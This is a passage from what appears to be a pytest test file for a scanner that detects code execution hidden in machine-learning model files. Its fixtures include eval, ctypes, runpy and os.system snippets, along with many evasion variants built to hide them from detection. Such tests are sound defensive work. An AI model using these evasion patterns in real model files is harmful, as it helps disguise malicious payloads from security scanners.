            b"    setattr(ctypes.windll, 'kernel32', len)\n"
            b"    ctypes.windll.kernel32\n"
            b"    safe_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    setattr(safe_loader, 'payload', len)\n"
            b"    safe_loader.payload([])\n"
            b"    safe_browser = webbrowser.get()\n"
            b"    setattr(safe_browser, 'open', len)\n"
            b"    safe_browser.open([])\n"
            b"    return load.__name__\n"
            b"\x00MODEL-FRAMING"
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern"
            and finding.pattern in {"Web browser launch detected", "Native library loading detected"}
            for finding in findings
        )

    def test_scan_model_invalidates_safe_libraryloader_proof_after_member_write(self) -> None:
        source = (
            b"def payload():\n"
            b"    import builtins\n"
            b"    import ctypes\n"
            b"    import runpy\n"
            b"    original = runpy.run_path\n"
            b"    runpy.run_path = print\n"
            b"    loader = ctypes.LibraryLoader(len)\n"
            b"    loader.payload = builtins.setattr\n"
            b"    loader.payload(runpy, 'run_path', original)\n"
            b"    runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_independent_inert_libraryloader_after_other_rebound(self) -> None:
        source = (
            b"def payload():\n"
            b"    import ctypes\n"
            b"    first = ctypes.LibraryLoader(len)\n"
            b"    second = ctypes.LibraryLoader(len)\n"
            b"    first.payload = ctypes.CDLL\n"
            b"    second.payload.printf(b'x')\n"
        )

        assert "Native library loading detected" not in _execution_patterns(source)

    def test_scan_model_ignores_inert_libraryloader_metadata_assignment(self) -> None:
        source = (
            b"def payload():\n"
            b"    import ctypes\n"
            b"    loader = ctypes.LibraryLoader(len)\n"
            b"    loader.label = 'debug'\n"
            b"    loader.payload.printf(b'x')\n"
        )

        assert "Native library loading detected" not in _execution_patterns(source)

    def test_scan_model_detects_inert_libraryloader_dlltype_mapping_rebound(self) -> None:
        source = (
            b"def payload():\n"
            b"    import ctypes\n"
            b"    loader = ctypes.LibraryLoader(len)\n"
            b"    loader.__dict__['_dlltype'] = ctypes.CDLL\n"
            b"    loader.payload\n"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "mutation",
        [
            b"    loader.__setattr__('_dlltype', ctypes.CDLL)\n",
            b"    loader.__setattr__.__call__('_dlltype', ctypes.CDLL)\n",
        ],
    )
    def test_scan_model_detects_inert_libraryloader_bound_setattr_rebound(self, mutation: bytes) -> None:
        source = (
            b"def payload():\n"
            b"    import ctypes\n"
            b"    loader = ctypes.LibraryLoader(len)\n" + mutation + b"    loader.payload\n"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"def payload():\n"
                b"    import builtins\n"
                b"    import runpy\n"
                b"    original = runpy.run_path\n"
                b"    builtins.len = original\n"
                b"    runpy.run_path = len\n"
                b"    runpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"def payload():\n"
                b"    import builtins\n"
                b"    import ctypes\n"
                b"    original = ctypes.CDLL\n"
                b"    builtins.len = original\n"
                b"    loader = ctypes.LibraryLoader(len)\n"
                b"    loader.payload\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_detects_poisoned_implicit_builtin_safe_proof(
        self, source: bytes, expected_pattern: str
    ) -> None:

        assert expected_pattern in _execution_patterns(source)

    def test_scan_model_detects_native_load_after_inert_libraryloader_member_rebound(self) -> None:
        source = (
            b"def payload():\n"
            b"    import ctypes\n"
            b"    loader = ctypes.LibraryLoader(len)\n"
            b"    alias = loader\n"
            b"    loader.payload = ctypes.CDLL\n"
            b"    alias.payload('/missing')\n"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_detects_late_ctypes_subscript_alias_after_priority_window(self) -> None:
        source = _padded_source(b"\x00\xfffrom ctypes import cdll\n", b"cdll['payload']\n")

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("helper_import", "endpoint"),
        [
            (b"from builtins import getattr as helper\n", b"helper(ctypes_alias, 'CDLL')('payload')\n"),
            (b"from builtins import vars as helper\n", b"helper(ctypes_alias)['CDLL']('payload')\n"),
            (
                b"from builtins import (\n    getattr as helper,\n)\n",
                b"helper(ctypes_alias, 'CDLL')('payload')\n",
            ),
        ],
    )
    def test_scan_model_detects_late_ctypes_call_through_imported_builtin_helper(
        self, detector: JITScriptDetector, helper_import: bytes, endpoint: bytes
    ) -> None:
        padding = _priority_snippet_padding()
        source = b"\x00\xff" + helper_import + b"import ctypes as ctypes_alias\n" + padding + endpoint

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Native library loading detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        ("helper_import", "safe_rebind", "endpoint"),
        [
            (
                b"from builtins import getattr as helper\n",
                b"helper = lambda *_args: len\n",
                b"helper(ctypes_alias, 'CDLL')('payload')\n",
            ),
            (
                b"from builtins import vars as helper\n",
                b"helper = lambda *_args: {'CDLL': len}\n",
                b"helper(ctypes_alias)['CDLL']('payload')\n",
            ),
        ],
    )
    def test_scan_model_ignores_late_shadowed_imported_builtin_helper(
        self, detector: JITScriptDetector, helper_import: bytes, safe_rebind: bytes, endpoint: bytes
    ) -> None:
        padding = _priority_snippet_padding()
        source = b"\x00\xff" + helper_import + b"import ctypes as ctypes_alias\n" + padding + safe_rebind + endpoint

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern" and finding.pattern == "Native library loading detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        "mutation",
        [
            b"loader._dlltype = ctypes.CDLL\n",
            b"loader.__dict__['_dlltype'] = ctypes.CDLL\n",
            b"setattr(loader, '_dlltype', ctypes.CDLL)\n",
            b"vars(loader)['_dlltype'] = ctypes.CDLL\n",
        ],
    )
    def test_scan_model_detects_late_inert_libraryloader_dlltype_rebound(self, mutation: bytes) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xffimport ctypes\nloader = ctypes.LibraryLoader(len)\n" + padding + mutation + b"loader.payload\n"
        )

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Native library loading detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        "late_state",
        [
            b"loader.label = 'debug'\nloader.payload\n",
            b"loader._dlltype = len\nloader.payload\n",
        ],
    )
    def test_scan_model_ignores_late_inert_libraryloader_safe_state(self, late_state: bytes) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        source = b"\x00\xffimport ctypes\nloader = ctypes.LibraryLoader(len)\n" + padding + late_state

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern" and finding.pattern == "Native library loading detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        "definition",
        [
            b"@runpy_alias.run_path('payload.py')\ndef payload():\n    pass\n",
            b"def payload(value=runpy_alias.run_path('payload.py')):\n    pass\n",
            b"class Payload(runpy_alias.run_path('payload.py')):\n    pass\n",
            b"class Payload(metaclass=runpy_alias.run_path('payload.py')):\n    pass\n",
            b"def payload() -> runpy_alias.run_path('payload.py'):\n    pass\n",
        ],
    )
    def test_scan_model_detects_late_runpy_definition_time_call(self, definition: bytes) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        source = b"\x00\xffimport runpy as runpy_alias\n" + padding + definition

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Dynamic module execution detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        "definition",
        [
            b"@runpy_alias.run_path('payload.py')\ndef payload():\n    pass\n",
            b"def payload(value=runpy_alias.run_path('payload.py')):\n    pass\n",
        ],
    )
    def test_scan_model_ignores_late_safe_runpy_definition_time_call(self, definition: bytes) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        source = b"\x00\xffimport runpy as runpy_alias\nrunpy_alias.run_path = print\n" + padding + definition

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern" and finding.pattern == "Dynamic module execution detected"
            for finding in findings
        )

    def test_scan_model_ignores_late_deferred_runpy_annotation(self, detector: JITScriptDetector) -> None:
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xfffrom __future__ import annotations\n"
            b"import runpy as runpy_alias\n"
            + padding
            + b"def payload() -> runpy_alias.run_path('payload.py'):\n    pass\n"
        )

        findings = detector.scan_model(source, "onnx", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern" and finding.pattern == "Dynamic module execution detected"
            for finding in findings
        )

    def test_scan_model_ignores_late_ctypes_subscript_after_safe_rebind(self) -> None:
        source = _padded_source(b"\x00\xfffrom ctypes import cdll\n", b"cdll = {}\ncdll['payload']\n")

        assert "Native library loading detected" not in _execution_patterns(source)

    def test_scan_model_ignores_shadowed_delattr_before_safe_late_runpy_call(self) -> None:
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n",
            b"original = rp.run_path\nrp.run_path = print\nimport builtins\n"
            + b"builtins.delattr = lambda *args: None\n"
            + b"delattr(rp, 'run_path')\nrp.__dict__.setdefault('run_path', original)\nrp.run_path('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_invalidates_state_after_bound_explicit_dunder_callback(self) -> None:
        source = (
            b"def payload():\n"
            b"    import runpy\n"
            b"    original = runpy.run_path\n"
            b"    runpy.run_path = print\n"
            b"    class CallbackHost:\n"
            b"        def __getattr__(self, name):\n"
            b"            return setattr\n"
            b"    callback_host = CallbackHost()\n"
            b"    callback_host.__getattr__('mutate')(runpy, 'run_path', original)\n"
            b"    runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "source",
        [
            "callbacks = [f for f in [eval]]\ncallbacks[0]('1+1')",
            "callbacks = {name: callback for name, callback in [('run', eval)]}\ncallbacks['run']('1+1')",
            "for _x, callback in zip([0], [eval]):\n    callback('1+1')",
            (
                "class Base:\n"
                "    def run(self, callback): callback('1+1')\n"
                "class Child(Base):\n"
                "    def go(self): super().run(eval)\n"
                "Child().go()"
            ),
            "import operator\noperator.methodcaller('__call__', '1+1')(eval)",
            "import operator\noperator.attrgetter('__call__')(eval)('1+1')",
            "callbacks = []\ncallbacks.insert(0, eval)\ncallbacks[0]('1+1')",
            "callbacks = {}\ncallbacks.update({'run': eval})\ncallbacks['run']('1+1')",
        ],
    )
    def test_dangerous_builtin_analysis_tracks_additional_alias_flows(self, source: str) -> None:
        findings = JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source))

        assert "eval" in findings

    @pytest.mark.parametrize(
        "source",
        [
            "callbacks = [f for f in [len]]\ncallbacks[0]([])\nunused = eval",
            "callbacks = [f for f in [eval] if False]\ncallbacks[0]('1+1')",
            (
                "callbacks = {name: callback for name, callback in [('run', eval)]}\n"
                "callbacks['run'] = len\ncallbacks['run']([])"
            ),
            "for _x, callback in zip([0], [len]):\n    callback([])\nunused = eval",
            (
                "class Base:\n"
                "    def run(self, callback): callback([])\n"
                "class Child(Base):\n"
                "    def go(self): super().run(len)\n"
                "Child().go()\nunused = eval"
            ),
            "import operator\noperator.methodcaller('__str__')(eval)",
            "import operator\noperator.attrgetter('__name__')(eval)",
            "callbacks = []\ncallbacks.insert(0, eval)\ncallbacks[0] = len\ncallbacks[0]([])",
            ("callbacks = {}\ncallbacks.update({'run': eval})\ncallbacks.update(run=len)\ncallbacks['run']([])"),
        ],
    )
    def test_dangerous_builtin_analysis_ignores_safe_alias_near_matches(self, source: str) -> None:
        findings = JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source))

        assert "eval" not in findings

    def test_dangerous_builtin_analysis_handles_deep_folded_getattr_without_recursion(self) -> None:
        member_expression = " + ".join(["'ev'", *(["''"] * 1_000), "'al'"])
        tree = ast.parse(f"getattr(__builtins__, {member_expression})('1+1')")

        findings = JITScriptDetector._dangerous_builtin_calls_in_tree(tree)

        assert "eval" in findings

    @pytest.mark.parametrize(
        "data",
        [
            b"callbacks = {'run': eval}\ncallbacks.popitem()[1]('1+1')\n",
            b"callbacks = {'safe': len, 'run': eval}\ncallbacks.popitem()[1]('1+1')\n",
            b"callbacks = {'run': eval}\ndict.popitem(callbacks)[1]('1+1')\n",
            b"def identity(callback):\n    return callback\nidentity(eval)('1+1')\n",
            b"def identity(callback):\n    return callback\nidentity(callback=eval)('1+1')\n",
            b"identity = lambda callback: callback\nidentity(eval)('1+1')\n",
            b"callbacks = {'run': eval}\nfor _name, callback in callbacks.items():\n    callback('1+1')\n",
            b"import operator\noperator.getitem([eval], 0)('1+1')\n",
            b"callbacks = [len]\ncallbacks.__setitem__(0, eval)\ncallbacks[0]('1+1')\n",
            b"callbacks = [eval, len]\ncallbacks.reverse()\ncallbacks[1]('1+1')\n",
            b"iter([eval]).__next__()('1+1')\n",
            b"[eval][::-1][0]('1+1')\n",
            b"([eval] * 2)[1]('1+1')\n",
            b"([eval] * 100)[99]('1+1')\n",
            b"next(iter({'run': eval}.values()))('1+1')\n",
            b"((callback := eval), callback)[1]('1+1')\n",
        ],
    )
    def test_scan_model_detects_dynamic_callbacks_from_returned_mapping_values(self, data: bytes) -> None:
        findings = JITScriptDetector().scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    @pytest.mark.parametrize(
        "data",
        [
            b"callbacks = {'run': eval}\ndel callbacks['run']\ncallbacks['run']('1+1')\n",
            b"callbacks = [eval]\ndel callbacks[0]\ncallbacks.append(len)\ncallbacks[0]([])\n",
            b"callbacks = {'run': eval}\ncallbacks.popitem()\ncallbacks['run']('1+1')\n",
            b"callbacks = {'run': eval, 'safe': len}\ncallbacks.popitem()[1]([])\n",
            b"def identity(callback):\n    return callback\nidentity(len)([])\nunused = eval\n",
            b"def identity(callback):\n    callback = len\n    return callback\nidentity(eval)([])\n",
            (b"def choose(callback, enabled):\n    return callback if enabled else len\nchoose(eval, False)([])\n"),
            b"callbacks = {'run': len}\nfor _name, callback in callbacks.items():\n    callback([])\nunused = eval\n",
            b"import operator\noperator.getitem([len], 0)([])\nunused = eval\n",
            b"callbacks = [eval]\ncallbacks.__setitem__(0, len)\ncallbacks[0]([])\n",
            b"callbacks = [eval, len]\ncallbacks.reverse()\ncallbacks[0]([])\n",
            b"callbacks = [eval]\ncallbacks.clear()\ncallbacks.append(len)\ncallbacks[0]([])\n",
            b"iter([len]).__next__()([])\nunused = eval\n",
            b"[len][::-1][0]([])\nunused = eval\n",
            b"([len] * 2)[1]([])\nunused = eval\n",
            b"([len] * 100)[99]([])\nunused = eval\n",
            b"next(iter({'run': len}.values()))([])\nunused = eval\n",
            b"((callback := len), callback)[1]([])\nunused = eval\n",
        ],
    )
    def test_scan_model_ignores_removed_or_safe_dynamic_callbacks(self, data: bytes) -> None:
        findings = JITScriptDetector().scan_model(data, "pytorch", "payload.bin")

        assert not any(finding.type == "dangerous_builtin" for finding in findings)

    def test_strict_mode(self) -> None:
        """Test strict mode flags any JIT usage."""
        detector_normal = JITScriptDetector({"strict_mode": False})
        detector_strict = JITScriptDetector({"strict_mode": True})

        data = b"TorchScript torch.jit.script"

        findings_normal = detector_normal.scan_torchscript(data)
        findings_strict = detector_strict.scan_torchscript(data)

        assert not any(f.type == "jit_usage" for f in findings_normal)
        # Strict mode should flag JIT usage
        assert any(f.type == "jit_usage" for f in findings_strict)
        # Normal mode might not flag it as severely
        strict_warnings = [f for f in findings_strict if f.type == "jit_usage"]
        assert len(strict_warnings) > 0

    def test_custom_dangerous_ops(self):
        """Test adding custom dangerous operations."""
        config = {
            "custom_dangerous_ops": {
                "torch": ["my.custom.dangerous.op"],
                "tf": ["tf.my.dangerous.function"],
            }
        }
        detector = JITScriptDetector(config)

        # Test custom Torch op
        torch_data = b"my.custom.dangerous.op(payload)"
        findings = detector.scan_torchscript(torch_data)
        assert any("my.custom.dangerous.op" in getattr(f, "operation", "") for f in findings)

        # Test custom TF op
        tf_data = b"tf.my.dangerous.function(exploit)"
        findings = detector.scan_tensorflow(tf_data)
        assert any("tf.my.dangerous.function" in getattr(f, "operation", "") for f in findings)

    def test_ast_analysis(self, detector: JITScriptDetector) -> None:
        """Test Python AST analysis for dangerous patterns."""

        # Valid Python code with dangerous patterns
        python_code = b"""
def malicious():
    import os
    from subprocess import call

    eval('dangerous')
    exec(compile('code', 'string', 'exec'))
    __import__('sys').exit()
"""

        findings = detector._extract_and_check_python_code(python_code, "Test", "test")

        # Should detect through AST analysis
        ast_findings = [f for f in findings if "ast_" in getattr(f, "type", "")]
        assert len(ast_findings) > 0
        assert any("os" in getattr(f, "import_", "") for f in ast_findings)


class TestDetectJITScriptRisks:
    """Test the convenience function for file scanning."""

    def test_scan_file(self, tmp_path):
        """Test scanning a file for JIT/Script risks."""
        # Create a test file with dangerous content
        test_file = tmp_path / "model.pt"
        test_file.write_bytes(b"TorchScript\ntorch.ops.aten.system('evil')")

        findings = detect_jit_script_risks(str(test_file))
        assert len(findings) > 0
        assert any("torch.ops.aten.system" in str(f) for f in findings)

    def test_scan_file_detects_unmarked_dangerous_python_source(self, tmp_path: Path) -> None:
        test_file = tmp_path / "payload.bin"
        test_file.write_bytes(
            b"""
            def payload():
                import os
                return os.system("id")
            """
        )

        findings = detect_jit_script_risks(str(test_file))

        assert any(f.type == "dangerous_import" and f.import_ == "os" for f in findings)

    def test_file_not_found(self):
        """Test handling of non-existent files."""
        findings = detect_jit_script_risks("/non/existent/file.pt")
        assert len(findings) == 1
        assert findings[0].type == "error"
        assert "not found" in findings[0].message

    def test_file_too_large(self, tmp_path):
        """Test handling of files that are too large."""
        large_file = tmp_path / "large.pt"
        large_file.write_bytes(b"x" * 100)

        # Test with very small max_size
        findings = detect_jit_script_risks(str(large_file), max_size=50)
        assert len(findings) == 1
        assert findings[0].type == "error"
        assert "too large" in findings[0].message

    def test_model_type_detection_from_extension(self, tmp_path):
        """Test that model type is detected from file extension."""
        # Test PyTorch extensions
        for ext in [".pt", ".pth", ".pts", ".torchscript"]:
            test_file = tmp_path / f"model{ext}"
            test_file.write_bytes(b"torch.ops.aten.exec('bad')")
            findings = detect_jit_script_risks(str(test_file))
            assert any("torch.ops.aten.exec" in str(f) for f in findings)

        # Test TensorFlow extensions
        for ext in [".pb", ".h5", ".keras"]:
            test_file = tmp_path / f"model{ext}"
            test_file.write_bytes(b"tf.py_func(evil)")
            findings = detect_jit_script_risks(str(test_file))
            assert any("tf.py_func" in str(f) for f in findings)

        # Test ONNX extension
        test_file = tmp_path / "model.onnx"
        test_file.write_bytes(b"PythonOp custom")
        findings = detect_jit_script_risks(str(test_file))
        assert any("Python operator" in str(f) for f in findings)


def test_priority_assignment_aliases_skips_rootless_expensive_probes(monkeypatch: pytest.MonkeyPatch) -> None:
    # Rootless assignments cannot depend on a tracked alias. Replaying the whole
    # snippet for each literal assignment makes a small framed source CPU-bound.
    lines = ["import ctypes", *[f"v{index} = {index}" for index in range(400)], "alias = ctypes"]
    source = "\n".join(lines)
    tree = ast.parse(source)

    parse_calls = 0
    real_parse = ast.parse

    def counting_parse(*args: Any, **kwargs: Any) -> Any:
        nonlocal parse_calls
        parse_calls += 1
        return real_parse(*args, **kwargs)

    monkeypatch.setattr(jit_script_module.ast, "parse", counting_parse)
    aliases = jit_script_module._priority_assignment_aliases(source, tree, {"ctypes"})

    assert parse_calls == 0
    # The direct-reference alias is still discovered via the cheap fast path.
    assert b"alias" in aliases


def test_priority_assignment_aliases_preserves_wrapped_tracked_references() -> None:
    source = "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)"
    tree = ast.parse(source)

    aliases = jit_script_module._priority_assignment_aliases(source, tree, {"ctypes"})

    assert b"loader" in aliases


def test_first_body_statement_segment_bounds_nested_recursion() -> None:
    # A pathologically nested run of ``:`` headers must not exhaust the stack
    # (PR #1402 recursion follow-up); extraction returns a bounded segment instead.
    header = b"def f():\n"
    candidate = header + b"".join(b" " * (depth + 1) + b"if 1:\n" for depth in range(3000)) + b" " * 3001 + b"x = 1\n"
    segment = jit_script_module._first_body_statement_segment(candidate, len(header), 0)
    assert segment is not None


def _snippet_candidate(
    value: tuple[bytes, tuple[int, int]],
) -> tuple[bytes, tuple[int, int], tuple[tuple[int, int], ...]]:
    return value[0], value[1], (value[1],)


@pytest.mark.parametrize("prefix", [b"a" * 4095, b"\xff" * 4095, b"\xe2" * 4095])
def test_utf8_offset_decoder_keeps_multibyte_chunk_boundaries(prefix: bytes) -> None:
    """Decoded offsets include malformed bytes before and after a split UTF-8 character."""
    decoded, offsets = jit_script_module._decode_utf8_with_byte_offsets(prefix + b"\xe2\x82\xac\xffz")
    assert decoded == prefix.decode("utf-8", errors="ignore") + "€z"
    assert offsets[-2:] == [4098, 4100]


def _assert_late_prefix_typed_alias(case_alias_source: bytes) -> None:
    padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
    prefix = padding + case_alias_source

    typed_aliases = jit_script_module._typed_import_aliases(prefix)
    aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

    assert typed_aliases["wb"] == "webbrowser"
    assert aliases["alias"] == frozenset({("webbrowser", "open", False)})


@pytest.mark.parametrize(
    ("data", "kind", "include_builtin"),
    [
        (b"torch.ops.aten.system", "dangerous_operation", True),
        (b"torch.jit.save exec(", "torchscript_serialization_injection", True),
        (b"torch.jit.freeze add_module", "torchscript_graph_manipulation", False),
    ],
)
def test_jit_explicit_nulls_in_sparse_reports(data: bytes, kind: str, include_builtin: bool) -> None:
    findings = JITScriptDetector().scan_model(data, "pytorch")
    finding = next(f for f in findings if f.type == kind)
    sparse = finding.model_dump(exclude_unset=True, by_alias=True)

    assert sparse["code_snippet"] is None
    assert ("builtin" in sparse) == include_builtin
    assert ("import" in sparse) == include_builtin
    assert "details" not in sparse


@pytest.mark.parametrize("later", [b"eval", b"len"])
def test_incomplete_framed_snippet_keeps_later_findings(monkeypatch: pytest.MonkeyPatch, later: bytes) -> None:
    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
    first = b"\x00def first():\n    q=[len]*16\n    return q+q+q\n"
    second = b"\x00def second(v): return [" + later + b"][0](v)\n"
    findings = JITScriptDetector().scan_model(first + second, "onnx")
    assert any(f.details.get("reason") == "jit_sequence_work_limit" for f in findings)
    assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings) == (later == b"eval")


@pytest.mark.parametrize("prefix", ["", "(x := 1),"])
def test_many_calls_share_assignment_analysis(monkeypatch: pytest.MonkeyPatch, prefix: str) -> None:
    source = "import webbrowser as wb\n(" + prefix + "print(1)," * 64 + "wb.open('payload'))"
    original = jit_script_module._deterministic_named_expressions
    visits = 0

    def counted(expression: ast.AST, **kwargs: Any) -> list[ast.NamedExpr]:
        nonlocal visits
        if isinstance(expression, ast.Tuple):
            visits += 1
        return original(expression, **kwargs)

    monkeypatch.setattr(jit_script_module, "_deterministic_named_expressions", counted)
    _, detected = jit_script_module._compact_snippet_typed_print_overwrite_replay(source)

    assert ("webbrowser.open", "S109") in detected
    assert visits <= 2  # The number of replays must not grow with the number of calls.


@pytest.mark.parametrize("member", ["webbrowser.open", "ctypes.CDLL", "runpy.run_path"])
@pytest.mark.parametrize("rebind", [False, True])
def test_nested_reload_alias_can_be_shadowed(member: str, rebind: bool) -> None:
    module, operation = member.split(".")
    shadow = "restore: object = print\n" if rebind else ""
    source = (
        f"import importlib, {module} as m\n"
        f"m.{operation} = print\n"
        "_, [alias, restore] = 0, [m, importlib.reload]\n"
        f"{shadow}restore(alias)\n"
        f"m.{operation}('marker')"
    )
    findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
    assert any(f.type == "code_execution_pattern" for f in findings) is (not rebind)


@pytest.mark.parametrize("suffix", [b"", b"=", b"=  #", b"=\xff"])
def test_dotted_data_keeps_framed_import_without_assignment_scan(
    monkeypatch: pytest.MonkeyPatch, suffix: bytes
) -> None:
    class UnexpectedAssignmentProbe:
        def finditer(self, *args: Any) -> None:
            pytest.fail("No assignment operator is followed by a possible value")

    monkeypatch.setattr(jit_script_module, "_EMBEDDED_PYTHON_START_PATTERN", UnexpectedAssignmentProbe())
    prefix = b"N.  " * 4096 + suffix + b"\x00"
    starts = jit_script_module._embedded_python_start_offsets(prefix + b"import os\n", 0)
    assert list(starts) == [len(prefix)]


@pytest.mark.parametrize("separator", [" and ", " or ", " < "])
def test_uncertain_writes_scan_each_chain_suffix_once(separator: str, monkeypatch: pytest.MonkeyPatch) -> None:
    walk = ast.walk
    visits = 0

    def count_walk(node: ast.AST) -> Iterator[ast.AST]:
        nonlocal visits
        visits += 1
        yield from walk(node)

    monkeypatch.setattr(ast, "walk", count_walk)
    chain = separator.join(["enabled"] * 80)
    uncertain = jit_script_module._statement_has_uncertain_expression_execution
    assert not uncertain(ast.parse(chain + separator + "print(value)"))
    assert visits <= 81
    assert uncertain(ast.parse(chain + separator + "setattr(wb, 'open', print)"))


@pytest.mark.parametrize(
    ("expression", "calls", "uncertain"),
    [
        ("False and flag and setattr(x, 'f', print)", [], True),
        ("True or setattr(x, 'f', print)", [], False),
        ("False or setattr(x, 'f', print)", ["setattr"], False),
        ("1 > 2 < flag < setattr(x, 'f', print)", [], False),
        ("1 < 2 < flag < setattr(x, 'f', print)", ["setattr"], True),
        ("flag and False and setattr(x, 'f', print)", ["setattr"], True),
    ],
)
def test_late_call_reachability_and_uncertain_member_writes(expression: str, calls: list[str], uncertain: bool) -> None:
    statement = ast.parse(expression)
    assert jit_script_module._statement_has_uncertain_expression_execution(statement) is uncertain
    found = jit_script_module._deterministically_executed_expression_calls(ast.parse(expression, mode="eval").body)
    assert [ast.unparse(call.func) for call in found] == calls


@pytest.mark.parametrize(
    "action",
    [
        "flag and change()",
        "change() if flag else None",
        "flag and globals().__setitem__('cb', len)",
        "globals().update(cb=len) if flag else None",
        "[change() for _ in range(1) if flag]",
        "{_: change() for _ in range(1) if flag}",
        "[_ for _ in range(1) if flag if change()]",
    ],
)
def test_optional_writer_cannot_publish_a_definite_reset(action: str) -> None:
    setup = _GLOBAL_GETTER + "def change():global cb;cb=len\n"
    for prior in ["flag=False", "flag=bool()", "flag=unknown", "flag=True; flag=unknown"]:
        assert "eval" in _analyze_aliases(setup + prior + "\n" + action + "\nBox().child('1')")[0]
    assert _analyze_aliases(setup + "flag=True\n" + action + "\nBox().child('1')") == (set(), set())


@pytest.mark.parametrize("assertion", ["True, reset()", "flag, reset()", "reset()"])
def test_assert_cannot_publish_a_definite_reset(assertion: str) -> None:
    setup = _GLOBAL_GETTER + "cb=VALUE\ndef reset():global cb;cb=len;return True\n"
    _assert_writer_callbacks(setup + f"assert {assertion}\nBox().child('0')")


def test_short_circuit_comparison_writer() -> None:
    setup = _GLOBAL_GETTER + "def change():global cb;cb=len;return 3\n"
    for prior in ["1 > 2", "unknown < 2", "unknown < 1 < 2", "flag=False\nflag == 1 < 2"]:
        assert "eval" in _analyze_aliases(setup + prior + " < change()\nBox().child('1')")[0]
    for prior in ["1 < 2", "flag=True\nflag == 1 < 2"]:
        assert _analyze_aliases(setup + prior + " < change()\nBox().child('1')") == (set(), set())


def test_optional_writer_argument_cannot_erase_the_skipped_callback() -> None:
    source = "cb=eval\ndef change(x):pass\nflag and change(cb:=len)\ncb('0')"
    calls, limits = _analyze_aliases(source)
    assert "eval" in calls or "jit_unresolved_property" in limits


def test_decorator_can_replace_a_writer_with_an_inert_callable() -> None:
    source = (
        "cb=INITIAL\nclass Box:\n @property\n def child(self):return cb\n"
        "def deco(f):return TARGET\n@deco\ndef change():global cb;cb=VALUE\n"
        "change()\nBox().child('0')"
    )
    for initial, value in [("eval", "len"), ("len", "eval")]:
        program = source.replace("INITIAL", initial).replace("VALUE", value)
        assert _analyze_aliases(program.replace("TARGET", "lambda:None")) == ({initial} & {"eval"}, set())
        assert _analyze_aliases(program.replace("TARGET", "f")) == ({value} & {"eval"}, set())
        assert "eval" in _analyze_aliases(program.replace("TARGET", "unknown"))[0]


@pytest.mark.parametrize("definition", ["def f(x=(deco:=safe)):pass", "class C:\n global deco\n deco=safe"])
def test_decorator_selected_before_definition_effects(definition: str) -> None:
    setup = _GLOBAL_GETTER + "cb=len\ndef deco(f):global cb;cb=VALUE;return f\ndef safe(f):return f\n"
    _assert_writer_callbacks(setup + f"@deco\n{definition}\nBox().child('0')")


@pytest.mark.parametrize(
    "branch",
    [
        "if flag:cb=VALUE;return",
        "while True:cb=VALUE;return",
        "for _ in [1]:cb=VALUE;return",
        "for _ in [1]:pass\n else:cb=VALUE;return",
        "match flag:\n  case True:cb=VALUE;return",
        "if not flag:pass\n else:cb=VALUE;return",
        "try:raise ValueError\n except ValueError:cb=VALUE;return",
        "try:unknown()\n except ValueError:cb=VALUE;return",
    ],
)
def test_early_return_publishes_writes_without_changing_the_continuation(branch: str) -> None:
    setup = _GLOBAL_GETTER + f"cb=len\ndef change(flag):\n global cb\n {branch}\n"
    _assert_writer_callbacks(setup + " cb=len\nchange(True)\nBox().child('0')")
    assert _analyze_aliases(setup.replace("VALUE", "eval") + " cb('0')\nchange(False)") == (set(), set())


@pytest.mark.parametrize(
    "program",
    [
        "def reset():global cb;cb=len\ntry:1/0;reset()\nfinally:",
        "def reset():global cb;1/0;cb=len\ntry:reset()\nfinally:",
        "def change():global cb;cb=VALUE;1/0;cb=len\ncb=len\ntry:change()\nfinally:",
